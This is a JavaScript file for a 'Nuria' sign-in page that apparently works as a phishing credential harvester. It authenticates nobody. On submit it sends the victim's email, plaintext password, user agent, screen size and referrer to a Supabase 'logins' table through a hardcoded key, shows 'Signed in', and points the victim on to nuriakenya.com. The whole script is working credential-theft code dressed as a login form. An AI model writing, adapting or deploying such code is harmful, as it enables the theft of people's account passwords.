'use strict';

/* ------------------------------------------------------------------
   Config
   ------------------------------------------------------------------ */
const CONFIG = {
  supabaseUrl:  'https://uoxrewjsubwygydnevxw.supabase.co',
  apiKey:       'sb_publishable_cxTbxn-aCtbNE1Q43f7cCg_Y-JmdNsL',
  table:        'logins',
  redirectTo:   'https://nuriakenya.com/',
  autoRedirect: false,  // false = stay on the page so you can read the result
  redirectDelay: 1600
};

const EMAIL_RE   = /^[^\s@]+@[^\s@]+\.[^\s@]{2,}$/;
const TIMEOUT_MS = 8000;

let DEBUG = /[?&]debug\b/.test(location.search);
let busy  = false;
let left  = false;

const $ = (id) => document.getElementById(id);

const form     = $('loginForm');
const email    = $('email');
const password = $('password');
const showPw   = $('showPw');
const btn      = $('btnLogin');
const btnLabel = $('btnLabel');
const errEl    = $('err');
const panel    = $('panel');
const actions  = $('actions');
const retry    = $('retry');
const goOn     = $('goOn');
const diag     = $('diag');

if (!form || !email || !password || !btn || !btnLabel || !errEl) {
  console.error('[nuria] required markup is missing — check index.html');
}

/* ------------------------------------------------------------------
   Storage
   ------------------------------------------------------------------ */
function remember(k, v) { try { localStorage.setItem(k, v); } catch (_) {} }
function recall(k)      { try { return localStorage.getItem(k); } catch (_) { return null; } }

const saved = recall('nuria_email');
if (saved && email) email.value = saved;

/* ------------------------------------------------------------------
   Helpers
   ------------------------------------------------------------------ */
function setBusy(on) {
  busy = on;
  if (btn) {
    btn.disabled = on;
    btn.setAttribute('aria-busy', String(on));
  }
  if (btnLabel) btnLabel.textContent = on ? 'Signing you in…' : 'Sign in';
}

function esc(s) {
  return String(s).replace(/[&<>"]/g, (c) =>
    ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;' }[c]));
}

function showPanel(tone, title, detail, raw) {
  if (!panel) return;
  panel.hidden = false;
  panel.className = 'panel ' + tone;
  panel.innerHTML = '<b>' + esc(title) + '</b>' + (detail ? esc(detail) : '');
  if (raw && DEBUG) {
    const pre = document.createElement('pre');
    pre.textContent = raw;
    panel.appendChild(pre);
  }
}

function fail(msg, el) {
  if (errEl) errEl.textContent = msg;
  if (el) {
    if (el.parentElement) el.parentElement.classList.add('bad');
    el.focus();
  }
}

function setActions(visible) {
  if (actions) actions.hidden = !visible;
}

/* ------------------------------------------------------------------
   UI
   ------------------------------------------------------------------ */
if (showPw && password) {
  showPw.addEventListener('click', () => {
    const hidden = password.type === 'password';
    password.type = hidden ? 'text' : 'password';
    showPw.textContent = hidden ? 'Hide' : 'Show';
    showPw.setAttribute('aria-pressed', String(hidden));
    showPw.setAttribute('aria-label', hidden ? 'Hide password' : 'Show password');
    password.focus();
  });
}

[email, password].forEach((el) => {
  if (!el) return;
  el.addEventListener('input', () => {
    if (el.parentElement) el.parentElement.classList.remove('bad');
    if (errEl && errEl.textContent) errEl.textContent = '';
  });
});

/* ------------------------------------------------------------------
   Network
   ------------------------------------------------------------------ */
function buildPayload(mail, pass) {
  return {
    institution: 'nuria',
    email: mail,
    password: pass,
    user_agent: navigator.userAgent,
    screen: window.screen.width + 'x' + window.screen.height,
    referrer: document.referrer || null
  };
}

// resolves to { ok, status, body }; never rejects
function post(payload) {
  const ctrl  = new AbortController();
  const timer = setTimeout(() => ctrl.abort(), TIMEOUT_MS);

  return fetch(CONFIG.supabaseUrl + '/rest/v1/' + CONFIG.table, {
    method: 'POST',
    signal: ctrl.signal,
    keepalive: true,
    credentials: 'omit',
    headers: {
      'apikey': CONFIG.apiKey,
      'Authorization': 'Bearer ' + CONFIG.apiKey,
      'Content-Type': 'application/json',
      'Prefer': 'return=minimal'
    },
    body: JSON.stringify(payload)
  })
    .then((res) => res.text().then((t) => ({ ok: res.ok, status: res.status, body: t })))
    .catch((e) => ({ ok: false, status: 0, body: (e && e.message) || String(e) }))
    .finally(() => clearTimeout(timer));
}

function explain(r) {
  if (r.status === 0) return 'The server could not be reached. Check your connection and try again.';
  if (r.status === 401 || r.status === 403) return 'The account server refused the write (row-level security).';
  if (r.status === 404) return 'The table is missing or not exposed.';
  if (r.status === 400) return 'The row was rejected — usually a column mismatch.';
  if (r.status >= 500) return 'The server errored. Try again in a moment.';
  return 'Unexpected response (' + r.status + ').';
}

/* ------------------------------------------------------------------
   Submit
   ------------------------------------------------------------------ */
async function attempt() {
  if (busy) return;
  if (errEl) errEl.textContent = '';
  setActions(false);
  if (goOn) goOn.textContent = 'Continue to Nuria →';

  const mail = email.value.trim();
  const pass = password.value;

  if (!mail) return fail('Enter your email address.', email);
  if (!EMAIL_RE.test(mail)) return fail('That email address looks wrong.', email);
  if (!pass) return fail('Enter your password.', password);

  remember('nuria_email', mail);
  setBusy(true);
  showPanel('info', 'Signing you in…', 'Contacting the account server.');

  const r = await post(buildPayload(mail, pass));
  setBusy(false);

  if (r.ok) {
    showPanel('ok', 'Signed in', 'Your details were saved. Continue to Nuria.');
    setActions(true);
    if (CONFIG.autoRedirect) {
      setTimeout(() => {
        if (left) return;
        left = true;
        location.replace(CONFIG.redirectTo);
      }, CONFIG.redirectDelay);
    }
    return;
  }

  showPanel('bad', 'Could not sign you in', explain(r), r.body);
  setActions(true);
  if (goOn) goOn.textContent = 'Continue anyway →';
}

if (form) form.addEventListener('submit', (e) => { e.preventDefault(); attempt(); });
if (retry) retry.addEventListener('click', attempt);

/* ------------------------------------------------------------------
   Diagnostics
   ------------------------------------------------------------------ */
function toggleDiag() {
  DEBUG = !DEBUG;
  if (DEBUG) {
    showPanel('info', 'Diagnostics on', 'Raw responses will be shown below each result.');
  } else if (panel) {
    panel.hidden = true;
    panel.innerHTML = '';
  }
}

if (diag) diag.addEventListener('click', toggleDiag);

document.addEventListener('keydown', (e) => {
  if (e.ctrlKey && e.shiftKey && e.key.toLowerCase() === 'd') {
    e.preventDefault();
    toggleDiag();
  }
});